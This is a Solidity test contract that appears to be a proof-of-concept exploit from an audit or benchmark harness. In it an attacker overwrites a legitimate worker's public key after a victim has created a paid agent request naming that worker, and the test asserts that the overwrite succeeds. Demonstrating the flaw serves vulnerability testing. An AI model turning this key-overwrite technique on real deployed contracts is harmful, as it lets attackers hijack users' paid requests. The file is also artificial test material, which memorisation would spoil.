// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_467_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address victim = address(0xB0B);
        address attacker = address(0xA77);
        address legitWorker = address(0x1234);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();

        vm.prank(legitWorker);
        blueprint.setWorkerPublicKey(hex"1111");

        _victimCreatesPaidRequest(victim, legitWorker);

        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"deadbeef");

        bytes memory key = blueprint.getWorkerPublicKey(legitWorker);
        assertEq(key, hex"deadbeef", "legit worker key was not overwritten");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _victimCreatesPaidRequest(address victim, address legitWorker) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        bytes32 pid = keccak256("retroactive-key-overwrite-project");
        vm.prank(victim);
        blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            legitWorker,
            "https://server.example",
            address(mockToken)
        );
    }
}
